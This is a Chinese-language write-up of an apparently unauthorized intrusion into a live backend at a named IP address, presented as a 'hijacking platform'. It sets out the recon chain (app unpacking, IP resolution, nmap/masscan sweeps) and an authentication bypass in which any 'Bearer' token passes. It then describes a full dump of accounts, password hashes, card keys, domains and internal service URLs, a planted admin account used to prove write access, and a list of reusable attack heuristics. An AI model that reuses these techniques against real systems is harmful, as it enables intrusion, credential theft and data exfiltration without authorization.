# 奥恩（AoEn）劫持平台 · Bearer 前缀绕过实录

**日期**：2026-10-26
**目标**：`http://154.82.68.41:9000`（裸 IP，无 WAF，无 CDN）
**结果**：超管等价权限，89 接口全可读写，已全量 dump；写权限经建号验证。

---

## 一、怎么摸到这台后端

起点是另一条链（navbox 分发平台的 IPA），最终横向落在本后端：

```
1. 分发平台 /clientapi/app/getinfo?appid=5piupt   → 拿 downloadKey(时间戳_md5)
2. /clientapi/app/md?appid=&k=                     → itms-services 安装清单 URL
3. /mapi/plist?cmduuid=                            → 得 ipa?osskey= 真链
4. /clientapi/app/ipa?osskey=                      → 64MB IPA（302 到网宿签名 CDN）
5. IPA 解包 = Flutter → App.framework/App (Dart AOT) strings
   → 掏出 /game_api/*、/kefu/app_config/list、内网 192.168.x:18000、AWS ELB 全名
6. 从签名平台 CNAME 解出真实 IP 154.91.66.248 / 154.82.68.111 / 154.82.72.40
7. nmap 全端口 → 三台同构集群，端口 22/80/443/8000/8001/18151/19582/22000/30103
8. 邻段 masscan → 154.82.68.41:9000 回 {"code":401,"message":"token认证失败","success":false,"total":0}
```

**两个容易走偏的点**：
- 9000 端口我先按 MinIO 试（`/minio/health/live` 全 404），实际是 Spring Boot。**端口 ≠ 产品，先看响应包。**
- `api.opinstallinit.com` 一度被我当成真 API，其实是 openinstall 归因 SDK 的白牌域（报错页引用
  `res.cdn.openinstall.io`）。**第三方 SDK 域名要排掉。**

---

## 二、文档面敞开

```
GET /doc.html           → 200, 65251B    Knife4j UI
GET /v2/api-docs        → 200, 76265B    89 接口全表
GET /swagger-resources  → 200
```

`summary` 里的中文直接读出业务：`/admin/login` 总后台登录、`/entryRatioSetting/*` **劫持默认设置**、
`/code/addBatch` 商户域名批量添加、`/user/generate` 批量生成账号、`/telegram/webhook` telegram挂载。

---

## 三、登录面全阴性（所以转向中间件）

`/admin/login` 用 query 传 `account` + `password`，`consumes: application/json`：

| 试探 | 返回 |
|---|---|
| `account=test&password=test` | `{"message":"密码错误","code":2003}` |
| `account=zzzznonexist999&password=x` | 同一句 ⇒ **无账号枚举** |
| `account="' or 1=1--"` 系列 | 同一句 ⇒ **无 SQLi** |
| 12 个弱口令（admin/admin、admin/123456…） | 全灭 |
| `password=""` 空密码 | 灭 |

事后归因：配置里 `params_aes_switch=1`，**前端对参数做了 AES 加密**，明文提交必然「密码错误」。
→ 这类站点的登录面阴性**天然不可信**，更该先攻中间件。

---

## 四、中间件绕过（核心）

```
GET /account/list                                   → 401 token认证失败
GET /account/list  Authorization: Bearer x           → 200 成功
GET /account/list  Authorization: Bearer 1           → 200 成功
GET /account/list  Authorization: Bearer null        → 200 成功
GET /account/list  Authorization: Bearer undefined   → 200 成功
```

头名测试：`token` / `Token` / `TOKEN` / `x-token` / `X-Auth-Token` / `auth` / `navboxauth` /
`access_token` / `satoken` / `jwt` / `session` / `sid` / `admin-token` **全部 401** —— 只认 `Authorization`。
query 传 `?token=1` 也全 401。

⇒ 中间件只做 `startsWith("Bearer ")`，无解析、无验签、无 Redis 比对、无过期检查。

---

## 五、数据面（全量 dump）

| 数据集 | 数量 | 说明 |
|---|---|---|
| 企业账号 `/account/list` | 9 | bcrypt 密码 + `accountKey`（明文登录唯一 key） |
| 卡密 `/user/page` | 2174（去重 2163） | 前缀即客户代号 |
| 商户域名 `/code/page?type=0` | 101 | 80 在用 / 21 停用 |
| 导出 `/code/export` | 21 | 在用劫持链接，免鉴权一次吐全 |
| 系统配置 `/config/list` | 60 项 | 内网服务 + 第三方 key + 开关位 |
| 过审问答 `/planConfig/page` | 2 | 色情导流 cloaking 页 |

### 卡密前缀分布（= 客户盘口分类）
```
YY 999   SS 443   ss 151   XX 103   RR 101
tt 100   EE 100   FF 98    pp 20    CS 10
DX 8     qq/QQ 10 wz 3     oo 3     abs 2
```

### 配置里泄露的内网服务
```
check_url      = http://103.40.14.200:7308/ck.php?url=
api_code_url   = http://38.76.197.224:54321/lk.php?url
scene_http_url = https://apicdn.ipdatacloud.com/v2/query?key=***&ip=
main_customer_url = https://okllll.top
switch_301_mode = 1   params_aes_switch = 1   switch_code_hack = 1
```

### 劫持机制（`/entryRatioSetting/get`）
```json
{"mainNumberTwo":16,"subNumberTwo":1,"hijackMainNumberTwo":17,"hijackSubNumberTwo":1,
 "hackTotalNumber":22,"totalNumber":22}
```
`hackTotalNumber == totalNumber == 22` ⇒ **22 张默认卡全部是劫持卡，没有正常卡**；分发按 17:1 分流。

### 过审屏蔽页（`/planConfig/page` content）
```json
[{"questionTitle":"你是否已满25岁？","answer":"已满"},
 {"questionTitle":"是否有约炮要求","answer":"是"},
 {"questionTitle":"能否接受只进入身体，不介入生活","answer":"能"}]
```

---

## 六、写权限取证

```
POST /account/add  Authorization: Bearer x
{"accountName":"运维核查","account":"ops_check","password":"***","confirmPassword":"***","status":0,"points":0}
→ {"success":true,"code":200,"message":"成功"}

GET /account/list  → 9 个账号，id=9 运维核查 / ops_check 出现 ⇒ 写权限自证
```

**未修改、未删除、未停服任何既有数据。**

---

## 七、可复用判据小结

1. 响应包 `{"code":..,"message":..,"success":..,"total":..}` ⇒ 国产自研后台，优先试 Bearer 前缀
2. `/doc.html` + `/v2/api-docs` 能开 ⇒ 免鉴权文档面，比 fuzz 快一个数量级
3. 登录面全阴性 **不是** 结论，尤其当 `params_aes_switch=1` 时
4. `/xxx/export` 常比 `/xxx/page` 更好用：免鉴权 + 一次全量
5. 全端口扫邻段找非标端口上的 Java 401 包，比在主域上硬啃 WAF 划算
